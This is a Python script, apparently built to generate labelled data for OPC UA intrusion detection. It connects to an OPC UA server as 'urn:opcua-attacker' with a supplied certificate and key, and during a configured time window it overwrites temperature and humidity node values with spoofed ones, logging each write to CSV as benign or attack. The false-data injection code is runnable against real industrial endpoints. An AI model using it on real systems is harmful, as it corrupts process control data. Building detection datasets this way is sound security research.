import argparse
import csv
import time
import random
from datetime import datetime, timezone
from pathlib import Path

import yaml
from opcua import Client, ua
from generator import EnvSignalGenerator, GeneratorConfig



def load_config(path: str) -> dict:
    with open(path, "r", encoding="utf-8") as f:
        return yaml.safe_load(f)


def open_csv_writer(run_id: str):
    logs_dir = Path("logs")
    logs_dir.mkdir(exist_ok=True)
    csv_path = logs_dir / f"{run_id}.csv"

    f = open(csv_path, "w", newline="", encoding="utf-8")
    w = csv.writer(f)
    w.writerow(["ts_src","ts_recv","iat_ms","seq","T","RH","protocol","run_id","label_msg"])
    return w, f, csv_path


def benign_values():
    T = 25.0 + random.uniform(-0.5, 0.5)
    RH = 50.0 + random.uniform(-2.0, 2.0)
    return T, RH


def apply_attack(t_rel, T_b, RH_b, attack):
    if not attack.get("enabled", False):
        return T_b, RH_b, "benign"

    start_s = float(attack.get("start_s", 0))
    end_s   = float(attack.get("end_s", 0))
    if not (start_s <= t_rel <= end_s):
        return T_b, RH_b, "benign"

    if attack.get("type","spoof") == "spoof":
        return float(attack.get("spoof_T", T_b)), float(attack.get("spoof_RH", RH_b)), "attack"

    return T_b, RH_b, "benign"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-c","--config", required=True)
    args = ap.parse_args()
    cfg = load_config(args.config)

    endpoint = cfg["opc"]["endpoint"]
    node_ids = cfg["opc"]["node_ids"]
    attack   = cfg.get("attack", {})
    duration_s = float(cfg["duration_s"])
    rate_hz = float(cfg["rate_hz"])
    run_id = cfg["run_id"]

    seed = int(cfg.get("seed", 12345))
    gen = EnvSignalGenerator(GeneratorConfig(seed=seed, rate_hz=rate_hz))


    tls = cfg["tls"]  # attacker cert/key hier!
    cert_path = tls["cert"]
    key_path  = tls["key"]

    random.seed(int(cfg.get("seed", 12345)))
    dt = 1.0 / rate_hz
    steps = int(duration_s * rate_hz)

    w, f, csv_path = open_csv_writer(run_id)

    c = Client(endpoint)
    c.application_uri = "urn:opcua-attacker"
    c.set_security_string(f"Basic256Sha256,SignAndEncrypt,{cert_path},{key_path}")
    c.timeout = 4  # Sekunden (hilft gegen “ewig hängen”)

    print(f"[OPC ATTACK] Verbinde zu {endpoint}")
    c.connect()
    print("[OPC ATTACK] Verbunden.")

    try:
        nT = c.get_node(node_ids["temperature"])
        nH = c.get_node(node_ids["humidity"])

        print("[OPC ATTACK] Nutze Nodes:")
        print(f"  T  = {nT.nodeid}")
        print(f"  RH = {nH.nodeid}")

        t0 = time.time()
        last_recv = None
        seq = 0

        for _ in range(steps):
            ts_src = time.time()
            t_rel = ts_src - t0

            s = gen.next_sample()
            Tb, RHb = float(s["T"]), float(s["RH"])
            T, RH, label = apply_attack(t_rel, Tb, RHb, attack)

            ts = datetime.now(timezone.utc)
            dvT = ua.DataValue(ua.Variant(T, ua.VariantType.Double));  dvT.SourceTimestamp = ts
            dvH = ua.DataValue(ua.Variant(RH, ua.VariantType.Double)); dvH.SourceTimestamp = ts

            # ROBUST: bei Timeout einmal reconnect + retry
            try:
                nT.set_value(dvT)
                nH.set_value(dvH)
            except TimeoutError:
                c.disconnect()
                time.sleep(0.2)
                c.connect()
                nT = c.get_node(node_ids["temperature"])
                nH = c.get_node(node_ids["humidity"])
                nT.set_value(dvT)
                nH.set_value(dvH)

            ts_recv = time.time()
            iat_ms = 0.0 if last_recv is None else (ts_recv - last_recv) * 1000.0
            last_recv = ts_recv
            seq += 1

            w.writerow([f"{ts_src:.6f}", f"{ts_recv:.6f}", f"{iat_ms:.3f}", seq,
                        f"{T:.3f}", f"{RH:.3f}", "opcua", run_id, label])

            time.sleep(dt)

    finally:
        f.close()
        c.disconnect()
        print("[OPC ATTACK] Verbindung geschlossen")
        print(f"[OPC ATTACK] CSV: {csv_path}")


if __name__ == "__main__":
    main()
